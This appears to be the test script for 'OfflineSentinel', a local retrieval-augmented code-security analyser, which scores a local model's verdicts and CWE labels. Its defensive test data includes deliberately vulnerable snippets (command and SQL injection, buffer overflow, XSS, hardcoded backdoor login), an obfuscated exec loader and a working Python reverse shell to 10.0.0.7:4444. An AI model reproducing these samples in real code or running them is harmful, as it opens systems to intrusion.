"""OfflineSentinel RAG test: without Open WebUI, directly against Ollama.

1) splits every knowledge-base document (cwe/ and malware/) into chunks at '## ' headings,
2) embeds them with qwen3-embedding:0.6b,
3) for each test finds the closest chunks and checks whether the expected document is among them,
4) with --llm, asks qwen3:8b (with model/system_prompt.md) for an analysis and scores
   VERDICT, CWE and line-number accuracy.

Test sets: the 14 built-in snippets below (Nehir) + tests/cases/cases.json (31 harder cases: zero-day-like
memory bugs, indirect data flow, logic bugs, tricky clean code, malicious samples).

Modes
    python -I rag_test.py                      # retrieval only (needs Ollama for embeddings)
    python -I rag_test.py --llm                # retrieval + model answer + score
    python -I rag_test.py --llm --static       # same message the model gets in Open WebUI with the filter
    python -I rag_test.py --llm --cpu          # run the model on the CPU (num_gpu 0)
    python -I rag_test.py --llm --think        # enable Qwen3 thinking mode
    python -I rag_test.py --tool-only          # NO Ollama needed: score only the static pre-scan filter
    python -I rag_test.py --only cases         # only tests/cases (or: --only builtin)
    python -I rag_test.py --llm --guide-full   # old behaviour: decision guide added to every request

By default the decision guides are normal retrievable documents, exactly like in Open WebUI.
Results are also written to tests/results_latest.csv. Uses only the standard library.
"""
import csv, importlib.util, json, math, re, sys, time, urllib.request
from pathlib import Path

OLLAMA = "http://localhost:11434"
EMBED_MODEL = "qwen3-embedding:0.6b"
LLM_MODEL = "qwen3:8b"
ROOT = Path(__file__).resolve().parent.parent
KB_DIRS = [ROOT / "knowledge-base" / "cwe", ROOT / "knowledge-base" / "malware"]
GUIDES = [ROOT / "knowledge-base" / "cwe" / "00-CWE-DECISION-GUIDE.md",
          ROOT / "knowledge-base" / "malware" / "00-MALWARE-DECISION-GUIDE.md"]
CASES = Path(__file__).resolve().parent / "cases"
SYSTEM_PROMPT = (ROOT / "model" / "system_prompt.md").read_text(encoding="utf-8")
TOP_K = 4

_spec = importlib.util.spec_from_file_location("osfilter", ROOT / "filter" / "offlinesentinel_filter.py")
osfilter = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(osfilter)

# (accepted CWEs, accepted VERDICTs, language, code)  -- built-in set (Nehir)
TESTS = [
    ({"CWE-78"}, {"VULNERABLE"}, "python",
     'import os\nfrom flask import request\nhost = request.args.get("h")\nos.system("nslookup " + host)'),
    ({"CWE-89"}, {"VULNERABLE"}, "python",
     'q = request.form["q"]\ncur.execute("SELECT * FROM product WHERE name LIKE \'%%%s%%\'" % q)'),
    ({"CWE-22"}, {"VULNERABLE"}, "python",
     '@app.route("/dl")\ndef dl():\n    ad = request.args["f"]\n    return open("/srv/files/" + ad).read()'),
    ({"CWE-502"}, {"VULNERABLE"}, "python",
     'import pickle, base64\n@app.post("/load")\ndef load():\n    obj = pickle.loads(base64.b64decode(request.data))\n    return str(obj)'),
    ({"CWE-787", "CWE-120", "CWE-121"}, {"VULNERABLE"}, "c",
     '#include <string.h>\nvoid f(char *s){\n    char b[16];\n    strcpy(b, s);\n}\nint main(int c, char **v){ f(v[1]); }'),
    ({"CWE-79"}, {"VULNERABLE"}, "javascript",
     'const msg = location.hash.slice(1);\ndocument.getElementById("o").innerHTML = msg;'),
    ({"CWE-94", "CWE-506"}, {"MALICIOUS"}, "python",
     'import base64, zlib\nexec(zlib.decompress(base64.b64decode("eJzLKCkpKLbS1zc0MTE=")))'),
    ({"CWE-798"}, {"MALICIOUS", "VULNERABLE"}, "python",
     'def login(u, p):\n    if u == "support" and p == "S3cr3t!":\n        return True\n    return check_db(u, p)'),
    ({"CWE-1333", "CWE-400"}, {"VULNERABLE"}, "python",
     'import re\nfrom flask import request\nx = request.args["x"]\nok = re.match(r"^(\\w+\\s?)*$", x)'),
    ({"CWE-367"}, {"VULNERABLE"}, "c",
     'if (access(path, W_OK) == 0) {\n    int fd = open(path, O_WRONLY);\n    write(fd, d, n);\n}'),
    # Malicious: reverse shell
    (set(), {"MALICIOUS"}, "python",
     'import socket, subprocess, os\ns = socket.socket()\ns.connect(("10.0.0.7", 4444))\nfor fd in (0, 1, 2):\n    os.dup2(s.fileno(), fd)\nsubprocess.call(["/bin/sh", "-i"])'),
    # Clean examples (false positive test)
    (set(), {"CLEAN"}, "python",
     'import subprocess, ipaddress\nhost = request.args.get("h")\nipaddress.ip_address(host)\nsubprocess.run(["ping", "-c", "1", host], shell=False, timeout=5)'),
    (set(), {"CLEAN"}, "python",
     'q = request.form["q"]\ncur.execute("SELECT * FROM product WHERE name LIKE ?", (f"%{q}%",))\nreturn jsonify(cur.fetchall())'),
    (set(), {"CLEAN"}, "c",
     '#include <stdio.h>\nvoid f(const char *s){\n    char b[16];\n    snprintf(b, sizeof(b), "%s", s);\n    puts(b);\n}'),
]


def load_tests(only):
    tests = []
    if only in ("all", "builtin"):
        for cwes, verdicts, lang, code in TESTS:
            tests.append({"name": f"builtin-{len(tests):02d}", "cwes": set(cwes), "verdicts": set(verdicts),
                          "lang": lang, "code": code, "lines": []})
    if only in ("all", "cases") and (CASES / "cases.json").exists():
        for c in json.loads((CASES / "cases.json").read_text(encoding="utf-8")):
            tests.append({"name": c["file"], "cwes": set(c["cwes"]), "verdicts": set(c["verdicts"]), "lang": c["lang"],
                          "code": (CASES / c["file"]).read_text(encoding="utf-8"), "lines": c.get("lines", []),
                          "docs": set(c.get("docs", []))})
    return tests


def post(path, data, timeout=900):
    req = urllib.request.Request(OLLAMA + path, json.dumps(data).encode(),
                                 {"Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return json.loads(r.read())


def embed(texts):
    out = []
    for i in range(0, len(texts), 32):
        out += post("/api/embed", {"model": EMBED_MODEL, "input": texts[i:i + 32]})["embeddings"]
    return out


def cos(a, b):
    return sum(x * y for x, y in zip(a, b)) / (math.sqrt(sum(x * x for x in a)) * math.sqrt(sum(y * y for y in b)))


def doc_label(text):
    """'# CWE-89: SQL Injection' -> 'CWE-89', '# Reverse Shell: ...' -> 'Reverse Shell' (same rule as tag_headings.py)."""
    m = re.search(r"^# (.+)$", text, re.M)
    return m.group(1).split(":")[0].strip() if m else "?"


def split_chunks(include_guides):
    chunks = []
    for folder in KB_DIRS:
        for f in sorted(folder.glob("*.md")):
            if not include_guides and f in GUIDES:
                continue
            text = f.read_text(encoding="utf-8")
            title = text.splitlines()[0].lstrip("# ").strip()
            label = doc_label(text)
            for i, b in enumerate(text.split("\n## ")):
                chunks.append({"doc": label, "text": f"[{title}]\n" + (b if i == 0 else "## " + b)})
    return chunks


def number_lines(code):
    return "\n".join(f"{i:>3}| {s}" for i, s in enumerate(code.splitlines(), 1))


def read_verdict(answer):
    m = re.search(r"VERDICT:\s*\**\s*(CLEAN|VULNERABLE|MALICIOUS)", answer, re.I)
    return m.group(1).upper() if m else "?"


def tool_verdict(res):
    v = res["verdict"]
    if v.startswith("NO RULE"):
        return "CLEAN"
    if v.startswith("SUSPICIOUS"):
        return "SUSPICIOUS"
    return v


def user_message(t, static):
    """Exactly what the model receives: with --static the Open WebUI filter output."""
    msg = f"Analyze this {t['lang']} code:\n```{t['lang']}\n{t['code'].rstrip()}\n```"
    if static:
        return osfilter.augment_message(msg)[0]
    return f"{t['lang']} code to analyze (with line numbers):\n```\n{number_lines(t['code'])}\n```"


def run_tool_only(tests, writer):
    ok = 0
    print(f"{'test':28} {'expected':22} {'tool':12} tool CWEs")
    for t in tests:
        res = osfilter.analyze(t["code"], t["lang"])
        v = tool_verdict(res)
        cw = sorted({x["cwe"] for x in res["taint"]} | {f["cwe"] for f in res["findings"] if f["cwe"]})
        good = v in t["verdicts"]
        ok += good
        print(f"{t['name']:28} {'/'.join(sorted(t['verdicts'])):22} {('OK ' if good else 'X  ') + v:14} {cw}")
        writer.writerow([t["name"], "/".join(sorted(t["verdicts"])), "tool:" + v, good, "", "", "", "", ""])
    print(f"\nStatic filter alone: verdict correct {ok}/{len(tests)} "
          "(SUSPICIOUS counts as wrong; the LLM makes the final decision)")


def main():
    sys.stdout.reconfigure(encoding="utf-8")
    args = sys.argv[1:]
    only = args[args.index("--only") + 1] if "--only" in args else "all"
    tests = load_tests(only)
    out = open(Path(__file__).resolve().parent / "results_latest.csv", "w", newline="", encoding="utf-8")
    writer = csv.writer(out)
    writer.writerow(["test", "expected", "verdict", "verdict_ok", "cwe_ok", "line_ok", "retrieval", "seconds", "answer"])
    if "--tool-only" in args:
        run_tool_only(tests, writer)
        return

    llm, static, guide_full = "--llm" in args, "--static" in args, "--guide-full" in args
    options = {"temperature": 0, "seed": 42, "num_ctx": 8192}   # same as the Modelfile
    if "--cpu" in args:
        options["num_gpu"] = 0
    guide = "\n\n---\n\n".join(g.read_text(encoding="utf-8") for g in GUIDES) if guide_full else ""
    chunks = split_chunks(include_guides=not guide_full)
    t0 = time.time()
    vectors = embed([c["text"] for c in chunks])
    print(f"{len(chunks)} chunks embedded ({time.time() - t0:.1f} s) | static filter: {'ON' if static else 'off'} "
          f"| guide: {'always in context' if guide_full else 'retrieved like any document'}\n")

    r1 = rk = rn = 0
    v_ok = c_ok = l_ok = l_n = 0
    times = []
    for t in tests:
        msg = user_message(t, static)
        q_text = msg if static else t["code"]
        query = f"Instruct: Find the document that explains the security vulnerability or malicious behavior in this code\nQuery: {q_text}"
        qv = embed([query])[0]
        ranked = sorted(range(len(chunks)), key=lambda i: -cos(qv, vectors[i]))[:TOP_K]
        found = [chunks[i]["doc"] for i in ranked]
        want = (t["cwes"] | t.get("docs", set())) & {c["doc"] for c in chunks}   # expected documents
        label = "/".join(sorted(t["cwes"] | t.get("docs", set()))) or "-"
        if want:
            rn += 1
            r1 += found[0] in want
            rk += bool(want & set(found))
            mark = "OK " if found[0] in want else ("~  " if want & set(found) else "NO ")
        else:
            mark = "   "
        print(f"[{mark}] {t['name']:26} expected {label[:30]:30} {'/'.join(sorted(t['verdicts'])):20} -> retrieval {found}")
        if not llm:
            writer.writerow([t["name"], "/".join(sorted(t["verdicts"])), "", "", "", "", "|".join(found), "", ""])
            continue
        context = (guide + "\n\n---\n\n" if guide else "") + "\n\n---\n\n".join(chunks[i]["text"] for i in ranked)
        prompt = f"Relevant sections from the knowledge base:\n{context}\n\n=====\n{msg}"
        t1 = time.time()
        reply = post("/api/chat", {"model": LLM_MODEL, "stream": False, "think": "--think" in args,
                                   "options": options,
                                   "messages": [{"role": "system", "content": SYSTEM_PROMPT},
                                                {"role": "user", "content": prompt}]})
        answer = reply["message"]["content"].strip()
        elapsed = time.time() - t1
        times.append(elapsed)
        verdict = read_verdict(answer)
        findings_part = answer.split("Fix:")[0]
        stated = {f"CWE-{n}" for n in re.findall(r"CWE-(\d+)", findings_part)}
        vd = verdict in t["verdicts"]
        cd = bool(stated & t["cwes"]) if t["cwes"] else True
        ld = None
        if t["lines"]:
            l_n += 1
            said = {int(n) for n in re.findall(r"lines?\s+(\d+)", findings_part)}
            said |= {int(a) + k for a, b in re.findall(r"lines?\s+(\d+)\s*[-–]\s*(\d+)", findings_part)
                     for k in range(int(b) - int(a) + 1)}
            ld = bool(said & set(t["lines"]))
            l_ok += ld
        v_ok += vd
        c_ok += cd
        print(f"      VERDICT {'✔' if vd else '✘'} {verdict:10} CWE {'✔' if cd else '✘'} {sorted(stated)}  "
              f"line {'-' if ld is None else ('✔' if ld else '✘')}  ({elapsed:.1f} s)")
        for line in answer.splitlines():
            print("      | " + line)
        print()
        writer.writerow([t["name"], "/".join(sorted(t["verdicts"])), verdict, vd, cd, ld, "|".join(found),
                         f"{elapsed:.1f}", answer.replace("\n", " ")[:1500]])

    n = len(tests)
    print(f"\nRetrieval  Top-1: {r1}/{rn}   Top-{TOP_K}: {rk}/{rn}")
    if llm:
        print(f"VERDICT correct: {v_ok}/{n}   CWE correct: {c_ok}/{n}   line correct: {l_ok}/{l_n}   "
              f"average time: {sum(times) / len(times):.1f} s")
    out.close()


if __name__ == "__main__":
    main()
